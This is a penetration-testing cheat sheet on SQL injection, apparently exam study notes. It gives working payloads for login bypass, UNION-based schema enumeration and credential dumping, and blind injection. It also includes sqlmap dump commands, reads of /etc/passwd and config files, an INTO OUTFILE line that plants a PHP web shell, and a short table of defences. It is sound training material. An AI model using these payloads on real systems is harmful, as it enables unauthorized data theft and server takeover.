# 11 — SQL Injection (SQLi)
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ WEB_HUB]]

> [!TLDR]
> **WHEN:** User input is concatenated directly into SQL queries without proper sanitization or parameterization.
>
> **FLOW:** DETECT (`'`, `"`) → FINGERPRINT (Error/Blind/UNION) → ENUMERATE (DB, Tables, Columns) → EXTRACT DATA / RCE
>
> **PRIMARY CHECKS:** `'`, `"`, `')`, `ORDER BY`, `UNION SELECT`, `SLEEP()`, `sqlmap`
>
> **GOAL:** Bypass authentication, extract sensitive database contents, read/write server files, or achieve Remote Code Execution (RCE).

---

## 🎯 OBJECTIVE

Manipulate backend SQL queries by injecting malicious payloads. Move beyond simple `admin'--` proofs-of-concept to systematically enumerate the database schema, extract credentials, or escalate to full server compromise via file operations.

---

# 🔎 01 — DISCOVERY

## Automated

```bash
# SQLMap (The gold standard)
sqlmap -u "http://target.com/page.php?id=1" --batch --level=3 --risk=2

# Burp Suite Professional
# Active Scan with SQLi audit checks enabled
```

## Manual

### Injection Point Testing
Inject these into every input field, URL parameter, and HTTP header (e.g., `User-Agent`, `X-Forwarded-For`):
```text
'
"
')
")
'-- -
"/*
```

> [!CHECK]  
> **Look for:**
> - **Database Errors:** `You have an error in your SQL syntax...` (Goldmine for Error-based).
> - **Behavioral Changes:** Page content changes, missing elements, or different HTTP status codes (Boolean Blind).
> - **Time Delays:** The page takes significantly longer to load (Time-based Blind).

---

# 🧭 02 — DECISION TREE

```text
                     INPUT IDENTIFIED
                          │
                          ▼
                 Inject Single Quote (')
                          │
                          ▼
                 How does the app respond?
                    │
        ┌───────────┼───────────┬───────────┐
        ▼           ▼           ▼           ▼
    SQL Error   Content     Same Content   Time Delay
    Appears     Changes     but Slow       Detected
        │           │           │           │
        ▼           ▼           ▼           ▼
  Error-Based  UNION-Based  Boolean Blind  Time-Based
  Injection    Injection    Injection      Injection
        │           │           │           │
        └───────────┴─────┬─────┴───────────┘
                          ▼
                 Can we UNION?
                 (Test: ' UNION SELECT NULL-- -)
                          │
                         YES
                          ▼
                 Count Columns (ORDER BY)
                          │
                          ▼
                 Identify Visible Columns
                          │
                          ▼
                 Extract Data (schema, tables, columns)
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — Authentication Bypass

> [!WHEN]  
> Targeting login forms where input is directly concatenated into a `WHERE` clause.

### EXPLOIT
```sql
-- Standard bypass (MySQL/PostgreSQL/SQL Server)
admin' OR '1'='1'-- -
admin' OR 1=1#

-- Targeting specific ID (if username is unknown)
' OR id=5)-- -

-- Closing parenthesis scenario
admin') OR '1'='1'-- -
```
> [!WARNING]  
> **Comment Syntax Matters:** In MySQL, `--` **must** be followed by a space (`-- -`) or a control character to be recognized as a comment.

---

## Attack Vector 2 — UNION-Based Injection

> [!WHEN]  
> The application returns query results on the page, and you can append a `UNION SELECT` statement.

### STEP 1: Determine Column Count
```sql
-- Method A: ORDER BY (Increment until error)
' ORDER BY 1-- -   (Success)
' ORDER BY 4-- -   (Success)
' ORDER BY 5-- -   (Error: Unknown column) → 4 columns

-- Method B: UNION SELECT NULL
' UNION SELECT NULL, NULL, NULL, NULL-- - (Success)
```

### STEP 2: Identify Visible Columns
```sql
-- Replace NULLs with distinct numbers to see what renders
' UNION SELECT 1, 2, 3, 4-- -
-- If the page displays "2" and "3", those are your injection points.
```

### STEP 3: Extract Data
```sql
-- Database version & user
' UNION SELECT 1, @@version, user(), 4-- -

-- Enumerate databases
' UNION SELECT 1, schema_name, 3, 4 FROM information_schema.schemata-- -

-- Enumerate tables in target DB ('dev')
' UNION SELECT 1, table_name, 3, 4 FROM information_schema.tables WHERE table_schema='dev'-- -

-- Enumerate columns in 'users' table
' UNION SELECT 1, column_name, 3, 4 FROM information_schema.columns WHERE table_name='users'-- -

-- Dump credentials
' UNION SELECT 1, username, password, 4 FROM dev.users-- -
```

---

## Attack Vector 3 — Blind SQL Injection

> [!WHEN]  
> The application does not return database errors or query results, but behaves differently based on True/False conditions or time delays.

### Boolean-Based Blind
```sql
-- Test True vs False
admin' AND 1=1-- -  (Normal response)
admin' AND 1=2-- -  (Different/Empty response)

-- Extract data character by character (ASCII)
admin' AND ASCII(SUBSTRING(database(),1,1)) > 100-- -
```

### Time-Based Blind
```sql
-- MySQL
admin' AND SLEEP(5)-- -
admin' AND IF(1=1, SLEEP(5), 0)-- -

-- PostgreSQL
admin' AND pg_sleep(5)-- -

-- SQL Server
admin'; WAITFOR DELAY '0:0:5'-- -
```

> [!TIP]  
> Use `sqlmap` for blind injection. It automates the binary search algorithm to extract data character-by-character efficiently.
> ```bash
> sqlmap -u "URL" --technique=T --time-sec=5 --batch --dump
> ```

---

## Attack Vector 4 — File Operations (MySQL)

> [!WHEN]  
> The database user has the `FILE` privilege and `secure_file_priv` is empty/unrestricted.

### File Read (`LOAD_FILE`)
```sql
-- Read /etc/passwd
' UNION SELECT 1, LOAD_FILE('/etc/passwd'), 3, 4-- -

-- Read web config for DB credentials
' UNION SELECT 1, LOAD_FILE('/var/www/html/config.php'), 3, 4-- -
```

### File Write (`INTO OUTFILE`)
```sql
-- Deploy a web shell (use empty strings for clean output)
' UNION SELECT "", "<?php system($_REQUEST['cmd']); ?>", "", "" INTO OUTFILE '/var/www/html/shell.php'-- -
```
> [!WARNING]  
> File write requires the target directory to be writable by the database user (often `www-data`). Test with a dummy file first: `' UNION SELECT 1, 'test', 3, 4 INTO OUTFILE '/var/www/html/proof.txt'-- -`

---

# 🧪 04 — VERIFICATION

After exploitation:

```bash
# Verify UNION extraction
curl -s "http://target/page.php?id=1' UNION SELECT 1,user(),3,4-- -" | grep "@"

# Verify Blind extraction (via sqlmap output)
cat ~/.sqlmap/output/target/dump/dev/users.csv

# Verify RCE via file write
curl "http://target/shell.php?cmd=id"
```

> [!SUCCESS]  
> Database version, user credentials, or command output is successfully returned.

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> SQLi is primarily read-only, but file writes or stacked queries can leave persistent artifacts.

### Action
```sql
-- If you created a web shell, delete it via the shell itself or UNION
' UNION SELECT "", "<?php unlink('/var/www/html/shell.php'); ?>", "", "" INTO OUTFILE '/var/www/html/cleanup.php'-- -

-- Drop any tables created during testing (rare)
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
SQL INJECTION WORKFLOW
│
├── 1. Detect: Inject ' → Look for errors/behavior changes
├── 2. Fingerprint: @@version (MySQL), version() (Postgres), @@VERSION (MSSQL)
├── 3. Choose Vector:
│      ├── Results visible? → UNION
│      ├── No results, but True/False diff? → Boolean Blind
│      └── No diff, but slow? → Time-Based Blind
├── 4. Enumerate: information_schema (schemata → tables → columns)
├── 5. Extract: Dump target data or chain to RCE (INTO OUTFILE)
└── 6. Automate: Use sqlmap --batch --dump for efficiency
```

---

# ⚡ 07 — QUICK REFERENCE

| Goal | Payload / Command |
|---|---|
| Basic Auth Bypass | `admin' OR '1'='1'-- -` |
| Comment Out (MySQL) | `'-- -` (Note the space!) or `'#` |
| Count Columns | `' ORDER BY 5-- -` |
| Union Test | `' UNION SELECT NULL, NULL, NULL-- -` |
| Get DB User | `' UNION SELECT 1, user(), 3, 4-- -` |
| Get DB Version | `' UNION SELECT 1, @@version, 3, 4-- -` |
| List Tables | `' UNION SELECT 1, table_name, 3, 4 FROM information_schema.tables WHERE table_schema=database()-- -` |
| Time Delay (MySQL) | `' AND SLEEP(5)-- -` |
| SQLMap Basic Dump | `sqlmap -u "URL" --batch --dump` |
| SQLMap WAF Bypass | `sqlmap -u "URL" --tamper=space2comment,randomcase --batch` |

---

# 🛡️ 08 — DEFENSIVE NOTES

| Attack Vector | Detection | Mitigation |
|---|---|---|
| SQLi Payloads | WAF rules matching `UNION`, `SELECT`, `SLEEP` | **Parameterized Queries (Prepared Statements)** - The only 100% effective defense. |
| Error-Based | Database errors exposed in HTTP response | Disable verbose error messages in production; implement custom error pages. |
| File Read/Write | `LOAD_FILE` or `INTO OUTFILE` in query logs | Revoke `FILE` privilege from application DB users; set `secure_file_priv` to a safe, isolated directory. |
| Blind SQLi | High volume of similar requests with slight variations | Implement rate limiting; use Web Application Firewalls (WAF) with behavioral analysis. |

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **Context is everything in SQLi.** A payload that works in a `SELECT` statement might fail in an `UPDATE` or `INSERT`. Always pay attention to the surrounding syntax (quotes, parentheses, brackets) and use comments (`-- -`, `#`, `/*`) to cleanly terminate the injected payload and neutralize the rest of the original query. When in doubt, let `sqlmap` handle the heavy lifting of boundary detection (`--prefix`, `--suffix`).

> [!TLDR]  
> **1. Break the query (`'`) → 2. Fix the syntax (Comments/Parens) → 3. Choose Vector (UNION/Blind) → 4. Enumerate Schema → 5. Extract Data.**

---

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ WEB_HUB]]  ·  Manual home → [[README]]

> [!NOTE] 🔗 Related
> [[🔄 00_Shell_Workflow]] · [[🕸️ 03_Web_Shells]]
